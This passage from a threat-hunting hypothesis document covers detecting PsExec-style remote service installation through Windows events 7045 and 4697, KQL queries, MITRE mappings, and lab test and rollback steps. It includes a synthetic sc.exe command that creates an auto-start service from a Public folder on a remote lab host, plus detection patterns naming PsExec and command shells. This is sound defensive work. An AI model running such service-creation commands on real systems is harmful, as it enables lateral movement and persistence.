sc.exe \\LAB-PC2 create CS06LabSvc binPath= "C:\Users\Public\cs06svc.exe" start= auto
# Expected: 7045 with a Public path (suspicious) + 4697 revealing the principal
```

**Benign:**

```
[SYNTHETIC]
Printer driver install: 7045 ServiceType=kernel driver, ServiceFileName=C:\Windows\System32\DriverStore\... (official signed path)
```

### 5.7 Elastic queries (KQL — Discovery on Basic)

```text
# Q1: new service with a suspicious path (7045 — works without any audit policy)
event.code:"7045"
  and winlog.event_data.ServiceFileName:(*\\Users\\* or *\\Temp\\* or *\\Public\\* or *AppData* or *powershell* or *cmd.exe /c* or *PSEXESVC*)

# Q2: the same service from Security with the installer identity (after enabling Audit Security System Extension)
event.code:"4697"
  and winlog.event_data.ServiceFileName:(*\\Users\\* or *\\Temp\\* or *\\Public\\* or *AppData* or *PSEXESVC*)

# Q3: the PsExec footprint as a process
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.name:(PSEXESVC.exe or PSEXESVC-*.exe)

# Q4: processes launched by services.exe (first-pass review — needs an allowlist)
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.parent.name:"services.exe"
```

### 5.8 MITRE mapping

| ID | Name | Tactic | Relation to the hypothesis | Verification |
|---|---|---|---|---|
| T1569.002 | System Services: Service Execution | Execution | Execution via a temporary service (the PsExec pattern) — MITRE's description names PsExec explicitly | VERIFIED vs attack.mitre.org/techniques/T1569/002 (2026-10-22) |
| T1543.003 | Create or Modify System Process: Windows Service | Persistence / Privilege Escalation | The service installation itself as a persistence mechanism | VERIFIED vs attack.mitre.org/techniques/T1543/003 (2026-10-22) |
| S0029 | PsExec (Tool) | — | The official tool reference; its page documents the techniques used | VERIFIED vs attack.mitre.org/software/S0029 (2026-10-22) |
| T1021.002 | Remote Services: SMB/Windows Admin Shares | Lateral Movement | PsExec writes the binary to ADMIN$ | VERIFIED (listed on the S0029 page) (2026-10-22) |
| T1570 | Lateral Tool Transfer | Lateral Movement | Tool transfer between hosts via shares | VERIFIED (listed on the S0029 page) (2026-10-22) |

> The S0029 page also documents T1136.002 (Create Account: Domain Account) as an additional PsExec capability — add it to the analysis when account creation accompanies the activity.

### 5.9 False positives & noise control

| Noise source | Impact | Control |
|---|---|---|
| Software and driver installation waves | 7045 is very frequent on user machines | Allowlist by path + signature; focus alerts on user-writable paths |
| EDR/RMM agents installing services | Regular false positives on Q1/Q2 | Documented corporate allowlist (goes in the PR) |
| Legitimate IT use of PsExec | Q3 fires for every approved use | Approved host/account list + a usage-logging policy |
| Windows updates | Temporary services | Exclude StartType=OnDemand from Q1 when needed |

**Tuning principle:** the decisive alert combination = (7045 or 4697) + (user-writable path or PSEXESVC) + (LocalSystem/Auto) — the individual pieces are for exploration only.

### 5.10 Lab verification steps (Audit-first + Rollback)

1. **Baseline:** `auditpol /backup` + export current services: `sc query state= all > C:\LabBaseline\services-before.txt` and `reg export "HKLM\SYSTEM\CurrentControlSet\Services" C:\LabBaseline\services-reg-before.hiv` (large file — acceptable in the lab).
2. Enable Audit Security System Extension: `auditpol /set /subcategory:"Security System Extension" /success:enable`
3. Execute §5.6 between two isolated machines/VMs (PsExec from official Sysinternals download only).
4. Verify: 7045 then 4697 with the fields from §5.4, and PSEXESVC matched by Q3.
5. **Rollback:** `sc.exe \\LAB-PC2 delete CS06LabSvc` + `sc.exe \\LAB-PC2 delete PSEXESVC` + restore the baseline, prove removal with `sc query`, and record it in the EVIDENCE_LOG.

---
## 6. Unified MITRE ATT&CK summary (all identifiers verified against the primary source)

| ID | Official name | Tactics | Used in | Verification source | Status |
|---|---|---|---|---|---|
| T1059.001 | Command and Scripting Interpreter: PowerShell | Execution | H-01 | attack.mitre.org/techniques/T1059/001 | VERIFIED 2026-10-22 |
| T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Execution | H-02 | attack.mitre.org/techniques/T1059/003 | VERIFIED 2026-10-22 |
| T1047 | Windows Management Instrumentation | Execution | H-03 | attack.mitre.org/techniques/T1047 | VERIFIED 2026-10-22 |
| T1546.003 | Event Triggered Execution: WMI Event Subscription | Persistence, Privilege Escalation | H-03 | attack.mitre.org/techniques/T1546/003 | VERIFIED 2026-10-22 |
| T1569.002 | System Services: Service Execution | Execution | H-04 | attack.mitre.org/techniques/T1569/002 | VERIFIED 2026-10-22 |
| T1543.003 | Create or Modify System Process: Windows Service | Persistence, Privilege Escalation | H-04 | attack.mitre.org/techniques/T1543/003 | VERIFIED 2026-10-22 |
| T1134.004 | Access Token Manipulation: Parent PID Spoofing | Privilege Escalation, Stealth | H-01, H-02 | attack.mitre.org/techniques/T1134/004 | VERIFIED 2026-10-22 |
| T1021.002 | Remote Services: SMB/Windows Admin Shares | Lateral Movement | H-04 | attack.mitre.org/software/S0029 (Techniques Used) | VERIFIED 2026-10-22 |
| T1570 | Lateral Tool Transfer | Lateral Movement | H-04 | attack.mitre.org/software/S0029 (Techniques Used) | VERIFIED 2026-10-22 |
| S0029 | PsExec (Tool) | — | H-04 | attack.mitre.org/software/S0029 | VERIFIED 2026-10-22 |

> Every verification was performed by reading the primary attack.mitre.org pages on 2026-10-22 (not from secondary sources or memory). Any additional identifier proposed during review must pass the same step before being merged.

---

## 7. Shared data-collection prerequisites across the hypotheses (notice for the shared PR)

| Prerequisite | Purpose | Hypotheses relying on it | Default state |
|---|---|---|---|
| Audit Process Creation (Success) | 4688 | H-01, H-02, H-03 | Off by default — needs auditpol/GPO |
| Include command line in process creation events | Command line in 4688 | H-01, H-02, H-03 | Off by default (GPO) |
| Audit Security System Extension (Success) | 4697 | H-04 | Off by default — needs auditpol/GPO |
| PowerShell Script Block Logging | 4104 | H-01 | Off by default (GPO/Registry) |
| Sysmon 1 + WMI events (19–21) + 3 + 11 | The most precise source for all hypotheses | H-01..H-04 | Requires installing Sysmon with a config |
| WMI-Activity/Operational channel into Elastic | 5857/5858/5861 | H-03 | The channel exists in Windows; collection must be enabled in the integration |

> This table is the "shared contract" owned by CS-01..CS-05 infra work — any change to it goes through the shared PR and is never applied to the primary workstation.

---

## 8. Evidence & NOT RUN

### 8.1 Actually executed (RUN)

| Check | Command/method | Result |
|---|---|---|
| ATT&CK identifier verification | Reading the primary attack.mitre.org pages (§6 URLs) on 2026-10-22 | PASS — every ID in §6 matches the source |
| Event ID & prerequisite verification | Official learn.microsoft.com pages (§9): 4688, 4697, Audit Security System Extension, about_Logging_Windows, Sysmon docs | PASS — tables §2.3/§3.3/§4.4/§5.3 are built on them |
| ECS field-name verification | elastic.co ECS reference (Process fields) and Winlogbeat exported fields | PASS — with inline caveats about mapping differences between integration versions |
| Structural validation of this file | `python /home/z/my-project/scripts/validate_hunting_hypotheses.py` (task-specific local validator: verifies every mandatory hypothesis sub-section, SYNTHETIC labelling of executable examples, and the ATT&CK table) | PASS — see EVIDENCE_LOG output |
| Repository access diagnostics | `GIT_TERMINAL_PROMPT=0 git clone https://github.com/ob3mor/Threate-WIN-Hunter.git` | **Declared failure**: `fatal: could not read Username for 'https://github.com': terminal prompts disabled` (exit 128) — the repository is not accessible without authentication (private or non-existent). SSH attempt also failed: no ssh binary in the environment. The user page `github.com/ob3mor` is reachable (HTTP 200) but the repository is not among its visible public repos |

### 8.2 Not executed (NOT RUN — must never be treated as operational proof)

| Check | Reason | Implication |
|---|---|---|
| `python -m unittest discover -s tests -v` | No repo checkout — the `tests/` tree could not be fetched | Repository tests were never run |
| `python scripts/validate_samples.py` | No repo checkout — script and its samples unavailable | No verification with the repo's official validator |
| CS-01 deliverables inspection | No repo checkout and no project tooling access | **The CS-01 dependency is not documented as complete** — foundation files were prepared independently as the card allows, but **no integrated validation is claimed** until CS-01 is confirmed |
| SYNTHETIC scenario execution on real Windows | No isolated Windows VM available in the preparation environment | All `SYNTHETIC` scenarios were never planted |
| KQL execution against a live stack | No live Elastic stack attached to the preparation session | Queries are ready formulas only — their operation is unproven until tested in Discover |
| `git switch -c feature/cs-06-arwa` + `git push -u origin HEAD` + opening the PR | No write access to the repository (no credentials: no GitHub token, no gh CLI, no SSH keys) | The ready commands are in `PUSH_AND_PR_COMMANDS.sh` in the bundle, to be executed as soon as access is granted |
| Docker / additional isolation | Unavailable in the current environment | Recorded as an environmental constraint, not an execution failure |

> **Governing rule:** the SYNTHETIC artifacts prove only the logical contract of each hypothesis — they prove nothing about events actually reaching Elastic, about a working Kibana alert rule, or about any prevention on an endpoint.

---

## 9. Primary sources (accessed 2026-10-22)

**MITRE ATT&CK:**
- https://attack.mitre.org/techniques/T1059/001 (PowerShell)
- https://attack.mitre.org/techniques/T1059/003 (Windows Command Shell)
- https://attack.mitre.org/techniques/T1047 (Windows Management Instrumentation)
- https://attack.mitre.org/techniques/T1546/003 (WMI Event Subscription)
- https://attack.mitre.org/techniques/T1569/002 (System Services: Service Execution)
- https://attack.mitre.org/techniques/T1543/003 (Windows Service)
- https://attack.mitre.org/techniques/T1134/004 (Parent PID Spoofing)
- https://attack.mitre.org/software/S0029 (PsExec)
- https://attack.mitre.org/detectionstrategies/DET0202 (Behavioral Detection of Windows Command Shell Execution)
- https://attack.mitre.org/detectionstrategies/DET0489 (Behavior-chain detection for T1134.004)

**Microsoft Learn:**
- Event 4688: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688 (requires Audit Process Creation; command line via the Include command line GPO)
- Event 4697: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4697
- Audit Security System Extension: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-security-system-extension (the main reason for the recommendation: 4697)
- PowerShell Logging (4104 / Script Block Logging — off by default): https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows
- Sysmon: https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon and https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events (Event IDs 19–21: WMI filter/consumer/binding)
- Minimum recommended audit policy: https://learn.microsoft.com/en-us/windows/security/operating-system-security/device-management/use-windows-event-forwarding-to-assist-in-intrusion-detection

**Elastic:**
- ECS Process fields: https://www.elastic.co/docs/reference/ecs/ecs-process
- ECS field reference: https://www.elastic.co/docs/reference/ecs/ecs-field-reference
- Elastic Security ECS field reference: https://www.elastic.co/docs/reference/security/fields-and-object-schemas/siem-field-reference
- Winlogbeat exported fields: https://www.elastic.co/guide/en/beats/winlogbeat/8.19/exported-fields-ecs.html
- Subscriptions (Basic is free; features like suppression are higher-tier): https://www.elastic.co/subscriptions

**Trusted secondary sources (guidance only, never the basis for identifiers):**
- Red Canary Threat Detection Report — Windows Management Instrumentation (role of 5861): https://redcanary.com/threat-detection-report/techniques/windows-management-instrumentation/

---

## 10. Peer-review notes & PR boundaries

1. **CS-01 dependency:** foundation files were prepared independently. No integrated validation with CS-01 outputs is claimed in this work — it will be added as a follow-up once repository access exists and CS-01 status is confirmed.
2. **Shared contracts:** no changes to shared-contract files are proposed in this PR; §7 is notice-only. Any later change is reviewed with the contract owners.
3. **Reviewer decisions needed:** the actual data stream names in the deployment, and calibrating the allowlists (§3.7 Q1 and §5.9) against the real sample.
4. **Required follow-up deliverable:** the lab EVIDENCE_LOG (after executing §2.10/§3.10/§4.11/§5.10) — uploaded to the same branch or a follow-up PR.
5. **Proposed final state:** the card moves to Review & Testing now (files are reviewable), and Done only after accepted criteria plus an independent peer review — with unresolved environment checks remaining explicitly declared (§8.2).
